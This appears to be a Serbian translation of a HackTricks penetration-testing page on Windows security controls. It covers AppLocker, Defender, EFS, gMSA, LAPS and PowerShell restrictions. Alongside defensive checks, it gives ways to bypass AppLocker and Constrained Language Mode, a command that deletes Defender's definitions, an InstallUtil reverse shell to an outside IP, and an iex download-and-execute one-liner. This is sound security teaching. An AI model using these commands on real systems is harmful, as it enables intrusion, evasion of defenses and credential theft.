# <span class="translation-source-anchor" id="windows-security-controls"></span>Bezbednosne kontrole u Windowsu

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker политика

Бела листа апликација је списак одобрених софтверских апликација или извршних датотека које могу да се налазе на систему и да се на њему покрећу. Циљ је да се окружење заштити од штетног малвера и неодобреног софтвера који није у складу са конкретним пословним потребама организације.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) је Microsoft-ово **решење за стављање апликација на белу листу** и системским администраторима омогућава контролу над тим **које апликације и датотеке корисници могу да покрећу**. Омогућава **детаљну контролу** над извршним датотекама, скриптама, инсталационим датотекама за Windows, DLL датотекама, пакетним апликацијама и инсталатерима пакетних апликација.\
Организације често **блокирају cmd.exe и PowerShell.exe** и приступ писања одређеним директоријумима, **али све то може да се заобиђе**.

### <span class="translation-source-anchor" id="check"></span>Провера

Проверите које су датотеке/екстензије на црној/белој листи:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` проверава да ли су кандидати за датотеке дозвољени за одређени идентитет у складу са AppLocker смерницом. Тестирајте налог чији ће токен покренути садржај, јер правила могу да се односе на кориснике или групе; `Get-AppLockerFileInformation` је такође користан за преглед путање, хеша и метаподатака издавача које правила могу да користе за подударање.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Пре него што резултат теста који означава одбијање сматрате стварном блокадом, проверите **ефективни режим примене те колекције правила** и услугу Application Identity. `AuditOnly` процењује правила, али и даље дозвољава извршавање, док `NotConfigured` није исто што и онемогућено када та колекција садржи правила.<sup>[[7]](#references)</sup> Заустављена услуга `AppIDSvc` онемогућава примену AppLocker смерница.<sup>[[9]](#references)</sup> Ове провере разликују стварно заобилажење од смернице која никада није блокирала датотеку.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

За контролисани тест извршавања упоредите евиденцију догађаја AppLocker-а: **8003/8006** значе да би EXE/DLL или скрипта/MSI били блокирани у режиму ревизије; **8004/8007** значе да су заиста блокирани. Тестирајте исту врсту датотеке и идентитет као у предвиђеном начину извршавања.<sup>[[8]](#references)</sup>

Ова путања регистратора садржи конфигурације и смернице које примењује AppLocker, па се на тај начин може прегледати тренутни скуп правила која се спроводе на систему:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Zaobilaženje

- Корисне **фасцикле у које се може писати** за заобилажење AppLocker смерница: Ако AppLocker дозвољава извршавање било чега унутар `C:\Windows\System32` или `C:\Windows`, постоје **фасцикле у које се може писати** које можете да искористите за **заобилажење ових смерница**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Често **поуздане** бинарне датотеке [**„LOLBAS-а“**](https://lolbas-project.github.io/) такође могу бити корисне за заобилажење AppLocker-а.
- **Лоше написана правила такође могу да се заобиђу**
  - На пример, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** можете да направите **`allowed` фасциклу** било где, и она ће бити дозвољена.
  - Организације се често усредсређују и на **блокирање извршне датотеке `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, али заборављају на **друге** [**локације извршних датотека PowerShell-а**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), као што су `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` или `PowerShell_ISE.exe`.
- **Примена правила на DLL датотеке се веома ретко омогућава** због додатног оптерећења које може да изазове на систему и количине тестирања потребног да би се осигурало да ништа не престане да ради. Зато ће коришћење **DLL датотека као скривених приступних тачака помоћи у заобилажењу AppLocker-а**.
- Možete koristiti [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) za **izvršavanje koda u PowerShell-u** u bilo kom procesu i zaobilaženje AppLocker-a. Za više informacija pogledajte: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Skladište akreditiva

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Menadžer bezbednosnih naloga (SAM)

Lokalni akreditivi nalaze se u ovoj datoteci, a lozinke su heširane.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Lokalni bezbednosni autoritet (LSA) – LSASS

**Akreditivi** (heširani) se **čuvaju** u **memoriji** ovog podsistema radi jedinstvene prijave (Single Sign-On).\
**LSA** upravlja lokalnom **bezbednosnom politikom** (politikom lozinki, dozvolama korisnika...), **autentifikacijom**, **pristupnim tokenima**...\
LSA će **proveravati** dostavljene akreditive u datoteci **SAM** (za lokalnu prijavu) i **komunicirati** sa **kontrolerom domena** radi autentifikacije korisnika domena.

**Akreditivi** se **čuvaju** u **procesu LSASS**: Kerberos tiketi, NT i LM heševi, lozinke koje se lako dešifruju.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA tajne

LSA može da sačuva neke akreditive na disku:

- Lozinka naloga računara u usluzi Active Directory (kada kontroler domena nije dostupan).
- Lozinke naloga Windows usluga
- Lozinke za planirane zadatke
- Ostalo (lozinka IIS aplikacija...)

### NTDS.dit

To je baza podataka usluge Active Directory. Prisutan je samo na kontrolerima domena.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) je antivirusni program dostupan u Windows 10 i Windows 11, kao i u verzijama Windows Server-a. On **blokira** uobičajene alate za penetraciono testiranje, kao što je **`WinPEAS`**. Međutim, postoje načini da se **zaobiđu ove zaštite**.

### <span class="translation-source-anchor" id="check-1"></span>Провера

Da biste proverili **status** programa **Defender** , možete izvršiti PS cmdlet **`Get-MpComputerStatus`** (proverite vrednost **`RealTimeProtectionEnabled`** da biste saznali da li je aktivan):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Možete ga i enumerisati pokretanjem:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Šifrovani sistem datoteka (EFS)

EFS štiti datoteke šifrovanjem pomoću **simetričnog ključa** poznatog kao **ključ za šifrovanje datoteke (FEK)**. Ovaj ključ se šifruje korisnikovim **javnim ključem** i čuva u NTFS metapodacima `$EFS` datoteke (`$LOGGED_UTILITY_STREAM`), **a ne** u običnom alternativnom toku podataka `$DATA`.<sup>[[10]](#references)</sup> Kada je potrebno dešifrovanje, odgovarajući **privatni ključ** iz korisničkog digitalnog sertifikata otključava FEK. Konfigurisani agent za oporavak podataka (DRA) ima zasebnu šifrovanu kopiju FEK-a u polju za oporavak podataka.<sup>[[13]](#references)</sup>

**Situacije u kojima se dešifrovanje odvija bez korisnikove intervencije** obuhvataju:

- Kada se datoteke ili fascikle premeste na sistem datoteka koji ne podržava EFS, kao što je [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), automatski se dešifruju.
- Šifrovane datoteke koje se šalju preko mreže protokolom SMB/CIFS dešifruju se pre prenosa.

Ovaj metod šifrovanja omogućava **transparentan pristup** vlasniku šifrovanih datoteka. Međutim, sama promena lozinke vlasnika i prijavljivanje neće omogućiti dešifrovanje.

**Ključne napomene**:

- EFS koristi simetrični FEK koji je šifrovan korisnikovim javnim ključem.
- Za dešifrovanje se koristi korisnikov privatni ključ za pristup FEK-u.
- Automatsko dešifrovanje se odvija pod određenim uslovima, kao što su kopiranje na FAT32 ili prenos preko mreže.
- Vlasnik može da pristupi šifrovanim datotekama bez dodatnih koraka.

### <span class="translation-source-anchor" id="check-efs-info"></span>Provera informacija o EFS-u

Nemojte zaključivati da se koristi EFS na osnovu lokacije `%APPDATA%\Microsoft\Protect`: tu se čuvaju glavni ključevi DPAPI-ja za mnoge funkcije Windowsa.<sup>[[19]](#references)</sup> Umesto toga, pregledajte šifrovanu datoteku komandom `cipher /c "C:\path\file"` da biste prikazali korisničke i sertifikate za oporavak. Komande `cipher /e` i `cipher /d` šifruju i dešifruju datoteke za principal koji poseduje odgovarajući privatni ključ.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Dešifrovanje EFS datoteka

Ako komanda `cipher /c` prikaže sertifikat za oporavak, a imate njegov **odgovarajući privatni ključ DRA** u PFX datoteci, uvezite tu PFX datoteku u skladište sertifikata trenutnog korisnika, a zatim dešifrujte datoteku.<sup>[[11]](#references)[[12]](#references)</sup> Novogenerisani DRA sertifikat ne može da dešifruje starije datoteke: njegov javni ključ morao je da bude uključen već prilikom šifrovanja datoteke. Pristup preko ACL-a NTFS-a ili samo resetovanje lozinke naloga ne obezbeđuju potreban privatni ključ.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Postati Authority System

Ovaj pristup zahteva da **korisnik-žrtva** ima **pokrenut** **proces** na hostu. Ako je tako, iz sesije `meterpreter` možete da se lažno predstavite kao token procesa tog korisnika (`impersonate_token` iz `incognito`). Алтернативно, можете да `migrate` у процес корисника.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Познавање корисничке лозинке

Mimikatz може да увезе кориснички сертификат и приватни кључ, а затим да их употреби за дешифровање датотека заштићених EFS-ом.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Групно управљани сервисни налози (gMSA)

Microsoft је развио **групно управљане сервисне налоге (gMSA)** да би поједноставио управљање сервисним налозима у ИТ инфраструктурама. За разлику од традиционалних сервисних налога код којих је често омогућена поставка „**Лозинка никада не истиче**“, gMSA налози пружају безбедније решење којим се лакше управља:

- **Аутоматско управљање лозинкама**: gMSA налози користе сложену лозинку од 240 бајтова, која се обично мења сваких 30 дана. Контролери домена изводе је помоћу KDS кључног материјала, чиме се елиминише потреба за ручним ажурирањем лозинке.<sup>[[16]](#references)[[20]](#references)</sup>
- **Повећана безбедност**: Ови налози су имуни на закључавање и не могу да се користе за интерактивно пријављивање, што повећава њихову безбедност.
- **Подршка за више хостова**: gMSA налози могу да се деле на више хостова, па су идеални за сервисе који раде на више сервера.
- **Подршка за планиране задатке**: За разлику од управљаних сервисних налога, gMSA налози подржавају покретање планираних задатака.
- **Поједностављено управљање SPN-ом**: Систем аутоматски ажурира Service Principal Name (SPN) када дође до промена у sAMaccount детаљима или DNS имену рачунара, чиме се поједностављује управљање SPN-ом.

Контролер домена при читању конструише LDAP атрибут _**msDS-ManagedPassword**_ на основу материјала лозинке изведеног из KDS-а; та вредност није независно сачувана лозинка. Обично се мења сваких 30 дана.<sup>[[20]](#references)</sup> Враћени [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) **није шифрована лозинка**: његово поље `CurrentPassword` садржи лозинку у отвореном тексту.<sup>[[14]](#references)</sup> Приступ се проверава према `msDS-GroupMSAMembership`, па су обухваћени сви принципали којима су додељена права преузимања, не само администратори или хостови на којима се извршава сервис.<sup>[[15]](#references)</sup> LDAP веза мора да обезбеди поверљивост, на пример преко LDAPS-а или SASL заптивања.<sup>[[20]](#references)</sup>

За извођење лозинке ван мреже након откривања основног KDS кључа погледајте [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Ову лозинку можете да прочитате помоћу [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Више информација потражите у овој објави**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Такође, погледајте ову [веб-страницу](https://cube0x0.github.io/Relaying-for-gMSA/) о томе како извести **NTLM relay напад** да бисте **прочитали** **лозинку** за **gMSA** налог.<sup>[[3]](#references)</sup>

## LAPS

Приликом пописивања разликујте **застарели Microsoft LAPS** од изворне имплементације **Windows LAPS** . Windows LAPS је испоручен у ажурирањима за Windows од 11. априла 2023. и може да направи резервну копију управљане лозинке локалног администратора у **Windows Server Active Directory** или **Microsoft Entra ID**. У применама заснованим на AD-у може и да шифрује лозинке, чува историју шифрованих лозинки и управља DSRM лозинком контролера домена. Застарели MSI који се преузима је застарео у новијим верзијама Windows-а, мада Windows LAPS може да ради у режиму емулације застарелог система.<sup>[[6]](#references)</sup>

Pošto su Microsoft LAPS i Windows LAPS zasebne implementacije, utvrdite koja je primenjena pre nego što pokrenete napade specifične za atribute ili cmdlet-ove. Povezana stranica obuhvata otkrivanje, enumeraciju ACL-ova, preuzimanje, manipulaciju istekom i oporavak van mreže, bez ponavljanja tih postupaka ovde.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS režim ograničenog jezika

PowerShell [**Režim ograničenog jezika**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **ograničava mnoge funkcije** potrebne za efikasno korišćenje PowerShell-a, na primer blokira COM objekte, dozvoljava samo odobrene tipove .NET-a, XAML tokove rada, PowerShell klase i drugo.

### <span class="translation-source-anchor" id="check-2"></span>**Proverite**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Zaobilaženje

`powershell.exe -Version 2` predstavljao je zastarelo vraćanje na stariju verziju samo na računarima sa instaliranim opcionim mehanizmom PowerShell 2. Više nije uključen u ažurirana izdanja Windows 11 24H2 ni Windows Server 2025; nemojte ga smatrati aktuelnim načinom zaobilaženja CLM-a.<sup>[[17]](#references)</sup> Kada je aktivna kontrola aplikacija, PowerShell pokreće nepouzdani kôd u režimu ograničenog jezika, dok skripte kojima politika veruje mogu da se izvršavaju u režimu punog jezika.<sup>[[18]](#references)</sup>

Za starije konfiguracije možete koristiti [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Da biste ga kompajlirali, možda ćete morati** **da** _**dodate referencu**_ -> _Pregledaj_ ->_Pregledaj_ -> dodate `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` i **promenite projekat na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direktno zaobilaženje:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Obrnuta ljuska:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Možete koristiti [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) da **izvršite** PowerShell kôd u bilo kom procesu i zaobiđete ograničeni režim. Više informacija potražite: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS smernice za izvršavanje

Podrazumevano je podešeno na **restricted (ograničeno).** Glavni načini zaobilaženja ove smernice:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Više informacija možete pronaći [ovde](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfejs pružaoca bezbednosne podrške (SSPI)

To je API koji se može koristiti za autentifikaciju korisnika.

SSPI je zadužen za pronalaženje odgovarajućeg protokola za dve mašine koje žele da komuniciraju. Za to se prvenstveno koristi Kerberos. SSPI zatim pregovara o tome koji će se protokol za autentifikaciju koristiti; ti protokoli za autentifikaciju nazivaju se pružaoci bezbednosne podrške (SSP), nalaze se u svakoj Windows mašini u obliku DLL-a i obe mašine moraju da podržavaju isti protokol da bi mogle da komuniciraju.

### <span class="translation-source-anchor" id="main-ssps"></span>Glavni SSP-ovi

- **Kerberos**: Preferirani izbor
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** i **NTLMv2**: Razlozi kompatibilnosti
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Veb serveri i LDAP, lozinka u obliku MD5 heša
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL i TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Koristi se za dogovaranje protokola koji će se koristiti (Kerberos ili NTLM; Kerberos je podrazumevani izbor)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Tokom pregovaranja može se ponuditi više metoda ili samo jedna.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – kontrola korisničkog naloga

[Kontrola korisničkog naloga (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) je funkcija koja omogućava **upit za saglasnost za aktivnosti sa povišenim privilegijama**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Zaobilaženje AppLockera i PowerShell režima ograničenog jezika](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Kako dešifrovati EFS datoteke](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Prosleđivanje autentifikacije za gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 načina za zaobilaženje smernica za izvršavanje PowerShell skripti](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Korišćenje Windows PowerShell komandnih dodataka za AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Pregled sistema Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Rad sa AppLocker pravilima](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Korišćenje pregledača događaja sa AppLockerom](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker procesi i interakcije](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Tokovi datoteka (lokalni sistemi datoteka)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Naredba Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Naredba Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Pravljenje rezervne kopije privatnog ključa EFS agenta za oporavak](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Atribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Bezbedni nalozi usluge kojima se upravlja u grupi](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Funkcije uklonjene iz klijentskog sistema Windows](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Koristite App Control da biste zaštitili PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Event 4693 i glavni ključevi DPAPI-ja](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Konstrukcija atributa msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
